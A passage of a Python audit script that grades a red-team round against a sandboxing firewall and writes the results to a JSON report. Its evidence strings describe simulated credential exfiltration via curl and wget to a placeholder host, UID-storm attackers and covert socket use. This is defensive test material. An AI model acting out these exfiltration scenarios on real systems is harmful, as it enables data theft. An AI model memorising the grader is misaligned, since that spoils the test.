    h4_stats = host_userns["host_verbatim_4lib_stats"]
    host_verbatim_ok = (
        bool(hr["verbatim_plain_accepted"])
        and bool(hr["verbatim_4lib_accepted"])
        and bool(hr["wrapped_plain_accepted"])
        and bool(hr["wrapped_4lib_accepted"])
        and bool(host_userns["host_verbatim_4lib_all_4_present"])
        and hp_stats["has_heap"] and hp_stats["has_stack"] and hp_stats["has_vvar"]
        and hp_stats["has_vdso"] and hp_stats["has_vsyscall"] and hp_stats["has_anon_rw"] and hp_stats["has_anon_rx"]
    )
    docker_verbatim_ok = (
        bool(r1a03["docker_plain_has_vmas"])
        and bool(r1a03["docker_verbatim_plain_accepted"])
        and bool(r1a03["docker_wrapped_plain_accepted"])
        and bool(r1a03["docker_verbatim_4lib_accepted"])
        and bool(r1a03["docker_wrapped_4lib_accepted"])
        and bool(r1a03["kvm_verbatim_plain_accepted"])
        and bool(kvm_1a_maps["kvm_plain_has_specials"])
    )
    same_ns_all_true = (
        bool(r1a03["docker_same_ns_self"])
        and bool(hr["self_same_ns"])
        and bool(r26["py_selfid_self"])
        and bool(r26["py_immune_self"])
    )
    pass_1a03 = (
        bool(kvm_1a_maps["loaded_all_4"])
        and bool(kvm_1a_maps["benign_inos_match"])
        and bool(r1a03["live_4_accepted"])
        and host_verbatim_ok
        and docker_verbatim_ok
        and bool(r1a03["native_libffi_accepted"])
        and same_ns_all_true
    )
    all_results["L5R7-1A-03"] = {
        "defended": pass_1a03,
        "passed": pass_1a03,
        "root_cause_id": None if pass_1a03 else "RC-27",
        "evidence": (
            f"KVM loaded all 4 0o644 nlink=1 desktop libs={kvm_1a_maps['loaded_all_4']} (inos_match_lstat={kvm_1a_maps['benign_inos_match']}, kvm_verbatim_plain_ok={r1a03['kvm_verbatim_plain_accepted']}); "
            f"Host Rust verbatim kernel /proc/self/maps (plain={hp_stats['line_count']}L heap/stack/vvar/vdso/vsyscall/anon_rw/anon_rx=True, 4lib={h4_stats['line_count']}L): "
            f"plain={hr['verbatim_plain_accepted']}, 4lib={hr['verbatim_4lib_accepted']}, wrapped={hr['wrapped_plain_accepted']}/{hr['wrapped_4lib_accepted']}; "
            f"Docker Rust live libc::dlopen {r1a03['matched_4']}/4 accepted={r1a03['live_4_accepted']} & verbatim kernel maps: "
            f"plain={r1a03['docker_verbatim_plain_accepted']}, 4lib={r1a03['docker_verbatim_4lib_accepted']}, wrapped={r1a03['docker_wrapped_plain_accepted']}/{r1a03['docker_wrapped_4lib_accepted']}; "
            f"native /usr/bin/hearth-ctl+libc+[vdso]+anon_rx accepted={r1a03['native_libffi_accepted']}; "
            f"same_user_namespace(self): HostRust={hr['self_same_ns']}, DockerRust={r1a03['docker_same_ns_self']}, PySelfID={r26['py_selfid_self']}, PyImmune={r26['py_immune_self']}."
        ),
    }

    # --- Assemble Workstream 1C ---
    r1c_ipc = rust_parsed["L5R7-1C-01-IPC"]
    r1c_wall = rust_parsed["L5R7-1C-01-WALL"]
    ipc_econn_ok = bool(r1c_ipc["rejected_by_rust"]) and bool(r1c_ipc["py_returned_false"]) and (not bool(r1c_ipc["py_returned_true"]))
    all_4_ok = all(kvm_1c_wire["ok_results"].values()) and len(kvm_1c_wire["frames"]) == 4
    neg_map = kvm_1c_wire["neg_results"]
    all_5_neg_false = all(v is False for v in neg_map.values()) and len(neg_map) == 5
    rust_4_acc = r1c_wall["acc_scr"] and r1c_wall["acc_hold"] and r1c_wall["acc_num"] and r1c_wall["acc_str"]
    rust_4_trig = (
        r1c_wall["trig_scr"] and r1c_wall["trig_hold"] and r1c_wall["trig_num"]
        and r1c_wall["trig_str"] and r1c_wall["num_key_match"] and r1c_wall["str_ep_match"]
    )
    def_1c01 = ipc_econn_ok and all_4_ok and all_5_neg_false and rust_4_acc and rust_4_trig
    all_results["L5R7-1C-01"] = {
        "defended": def_1c01,
        "passed": def_1c01,
        "root_cause_id": None if def_1c01 else "RC-23",
        "evidence": (
            f"Live Rust Listener::request_verified ECONNRESET -> Python send_wall_cue_ipc() False={ipc_econn_ok}; "
            f"KVM 6-case SEQPACKET matrix: 5 neg False={all_5_neg_false} ({neg_map}), 4 b'ok' True={all_4_ok}; "
            f"compiled Rust Wall::apply_mesh_cue(): 4/4 accepted={rust_4_acc}, "
            f"live triggers(scr={r1c_wall['trig_scr']}, hold={r1c_wall['trig_hold']}, "
            f"num_198.51.100.71:9443={r1c_wall['trig_num']}, str_203.0.113.97:443={r1c_wall['trig_str']})."
        ),
    }

    r1c02 = rust_parsed["L5R7-1C-02"]
    def_1c02 = all("Sever" in r1c02[k] for k in ("curl_3m", "curl_10m", "wget_3m", "wget_10m")) and backup_test_ok
    all_results["L5R7-1C-02"] = {
        "defended": def_1c02,
        "passed": def_1c02,
        "root_cause_id": None if def_1c02 else "RC-15",
        "evidence": (
            f"Compiled hearth-wall Autonomous cred exfil to 198.51.100.87:443: curl(3MiB)={r1c02['curl_3m']}, "
            f"curl(10MiB)={r1c02['curl_10m']}, wget(3MiB)={r1c02['wget_3m']}, wget(10MiB)={r1c02['wget_10m']}; "
            f"upstream backup test={backup_test_ok}."
        ),
    }

    r1c03 = rust_parsed["L5R7-1C-03"]
    pass_1c03 = all(v == "None" for v in r1c03.values()) and len(r1c03) == 8
    all_results["L5R7-1C-03"] = {
        "defended": pass_1c03,
        "passed": pass_1c03,
        "root_cause_id": None if pass_1c03 else "RC-15",
        "evidence": f"Compiled hearth-wall 8 benign twins (6 MiB curl/wget non-cred + rsync/firefox/ssh/openvpn/cargo/git): {r1c03} ({sum(1 for v in r1c03.values() if v != 'None')}/8 FP).",
    }

    # --- Assemble Workstream 1D ---
    r1d01 = rust_parsed["L5R7-1D-01"]
    rc16 = py_shared["rc16"]
    def_1d01 = (
        all(rc16["inst_acc"]) and all(rc16["inst_rej"])
        and all(rc16["guard_acc"]) and all(rc16["guard_rej"])
        and r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4
        and rc16["shell_496_ok"] and len(rc16["residual_hits"]) == 0
    )
    all_results["L5R7-1D-01"] = {
        "defended": def_1d01,
        "passed": def_1d01,
        "root_cause_id": None if def_1d01 else "RC-16",
        "evidence": (
            f"Boundary UIDs [60000,60001,61999,64000,65500,65533] vs [0,999,65534,65535]: "
            f"installer.account()={sum(rc16['inst_acc'])}/6 & {sum(rc16['inst_rej'])}/4; "
            f"guard.CORE_UID={sum(rc16['guard_acc'])}/6 & {sum(rc16['guard_rej'])}/4; "
            f"Rust ABI->Wall->Responses={r1d01['rust_acc']}/6 & {r1d01['rust_rej']}/4; "
            f"shell_496_ok={rc16['shell_496_ok']}; residual <60000 refs={len(rc16['residual_hits'])}."
        ),
    }

    r1d02 = rust_parsed["L5R7-1D-02"]
    sc11 = c11_shared["sensor_c11"]
    sf11 = c11_shared["self_c11"]
    storm_ok = (
        (not r1d02["loss_12"]) and (not r1d02["loss_90"])
        and all("Sever" in r1d02[k] for k in ("unver_12", "py_12", "curl_12", "unver_90", "py_90", "curl_90"))
    )
    bpf_ok = bool(sc11["ok"]) and (sf11["blocked"] == 7) and bool(sf11["pid1_ok"]) and bool(sf11["daemon_ok"]) and (r1d02["covert_hits"] == 3)
    def_1d02 = storm_ok and bpf_ok
    all_results["L5R7-1D-02"] = {
        "defended": def_1d02,
        "passed": def_1d02,
        "root_cause_id": None if def_1d02 else "RC-17",
        "evidence": (
            f"UidStorm(1000) attackers: loss_12={r1d02['loss_12']}, loss_90={r1d02['loss_90']}, "
            f"12-eq=({r1d02['unver_12']},{r1d02['py_12']},{r1d02['curl_12']}), 90-rot=({r1d02['unver_90']},{r1d02['py_90']},{r1d02['curl_90']}); "
            f"C11 sensor ok={bool(sc11['ok'])} (sat1_ino={sc11['sat1_ino']}, sens={sc11['sens']}/1024); "
            f"C11 self blocked={sf11['blocked']}/7 (pid1={bool(sf11['pid1_ok'])}, daemon={bool(sf11['daemon_ok'])}); "
            f"Rust covert AF_PACKET/AF_VSOCK/AF_XDP={r1d02['covert_hits']}/3."
        ),
    }

    r1d03 = rust_parsed["L5R7-1D-03"]
    all_12 = list(r1d03["b12"]) + list(r1d03["b90"])
    pass_1d03 = all(v == "None" for v in all_12)
    all_results["L5R7-1D-03"] = {
        "defended": pass_1d03,
        "passed": pass_1d03,
        "root_cause_id": None if pass_1d03 else "RC-17",
        "evidence": f"UidStorm(1000) 6 benign twins (rsync/borg/thunderbird/git/firefox/ssh): 12-eq={r1d03['b12']}, 90-rot={r1d03['b90']} ({sum(1 for v in all_12 if v != 'None')}/12 collateral alerts).",
    }

    # Authoritative status of ALL 27 prior root causes (RC-01..RC-27)
    prior_rc_status = {
        "RC-01": "CLOSED" if r1a01["rc01_ok"] else "OPEN",
        "RC-02": "CLOSED" if r_mir["rc02_ok"] else "OPEN",
        "RC-03": "CLOSED" if py_shared["rc03_ok"] else "OPEN",
        "RC-04": "CLOSED" if all_results["L5R7-1B-01"].get("rc04_ok") else "OPEN",
        "RC-05": "CLOSED" if all_results["L5R7-1B-01"].get("rc05_ok") else "OPEN",
        "RC-06": "CLOSED" if (all_results["L5R7-1C-01"]["defended"] and all_results["L5R7-1C-02"]["defended"]) else "OPEN",
        "RC-07": "CLOSED" if (r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4) else "OPEN",
        "RC-08": "CLOSED" if (storm_ok and bool(sc11["ok"])) else "OPEN",
        "RC-09": "CLOSED" if bpf_ok else "OPEN",
        "RC-10": "CLOSED" if all_results["L5R7-1E-02"]["passed"] else "OPEN",
        "RC-11": "CLOSED" if py_shared["rc11_ok"] else "OPEN",
        "RC-12": "CLOSED" if rc12_ok else "OPEN",
        "RC-13": "CLOSED" if all_results["L5R7-1B-01"].get("cross_proc_ok") else "OPEN",
        "RC-14": "CLOSED" if all_results["L5R7-1C-01"]["defended"] else "OPEN",
        "RC-15": "CLOSED" if (all_results["L5R7-1C-02"]["defended"] and all_results["L5R7-1C-03"]["passed"]) else "OPEN",
        "RC-16": "CLOSED" if all_results["L5R7-1D-01"]["defended"] else "OPEN",
        "RC-17": "CLOSED" if (storm_ok and all_results["L5R7-1D-03"]["passed"]) else "OPEN",
        "RC-18": "CLOSED" if all_results["L5R7-1E-01"].get("rc18_ok") else "OPEN",
        "RC-19": "CLOSED" if (all_results["L5R7-1B-01"].get("cross_proc_ok") and all_results["L5R7-1B-01"].get("restart_dup_ok")) else "OPEN",
        "RC-20": "CLOSED" if (rc25_core_ok and all_results["L5R7-1A-03"]["passed"]) else "OPEN",
        "RC-21": "CLOSED" if all_results["L5R7-1E-01"].get("rc21_ok") else "OPEN",
        "RC-22": "CLOSED" if all_results["L5R7-1C-01"]["defended"] else "OPEN",
        "RC-23": "CLOSED" if all_results["L5R7-1C-01"]["defended"] else "OPEN",
        "RC-24": "CLOSED" if rc25_core_ok else "OPEN",
        "RC-25": "CLOSED" if rc25_core_ok else "OPEN",
        "RC-26": "CLOSED" if all_results["L5R7-1A-02"]["defended"] else "OPEN",
        "RC-27": "CLOSED" if (rc27_ok and all_results["L5R7-1A-03"]["passed"]) else "OPEN",
    }

    probe_records: list[dict[str, Any]] = []
    probes_defended = 0
    probes_broken = 0
    bt_passed = 0
    bt_total = 0
    for p in probes:
        r = all_results[p["id"]]
        rec = {
            **p,
            "defended": bool(r["defended"]),
            "passed": bool(r["passed"]),
            "root_cause_id": r.get("root_cause_id"),
            "evidence": r["evidence"],
        }
        probe_records.append(rec)
        if p["probe_type"] == "benign_twin":
            bt_total += 1
            if rec["passed"]:
                bt_passed += 1
        if rec["defended"]:
            probes_defended += 1
        else:
            probes_broken += 1

    new_rcs = build_new_root_causes(all_results)
    all_27_closed = all(v == "CLOSED" for v in prior_rc_status.values())
    verdict = (
        "ACCEPT"
        if (all_27_closed and probes_broken == 0 and bt_passed == bt_total and overlap == 0 and len(new_rcs) == 0)
        else "REVISE"
    )

    report = {
        "round": "Law5-R7",
        "commit": AUDITED_COMMIT,
        "verdict": verdict,
        "prior_rc_status": prior_rc_status,
        "total_probes": len(probe_records),
        "probes_defended": probes_defended,
        "probes_broken": probes_broken,
        "benign_twins_passed": bt_passed,
        "benign_twins_total": bt_total,
        "sha256_overlap_with_prior_366": overlap,
        "probes": probe_records,
        "new_root_causes": new_rcs,
    }
    out_path = Path(args.output)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"\n[Law5-R7] Verdict: {verdict}")
    print(f"[Law5-R7] Prior RCs CLOSED: {sum(1 for v in prior_rc_status.values() if v == 'CLOSED')}/27 (OPEN: {[k for k, v in prior_rc_status.items() if v != 'CLOSED']})")
    print(f"[Law5-R7] Probes: {probes_defended}/{len(probe_records)} defended, {probes_broken} broken | Benign Twins: {bt_passed}/{bt_total}")
    print(f"[Law5-R7] SHA-256 overlap vs prior 366: {overlap}")
    print(f"[Law5-R7] New Root Causes: {[rc['id'] for rc in new_rcs]}")
    for rec in probe_records:
        mark = "PASS" if rec["defended"] else "BROKEN"
        print(f"  [{mark}] {rec['id']} ({rec['workstream']}, {rec['probe_type']}): {rec['evidence']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
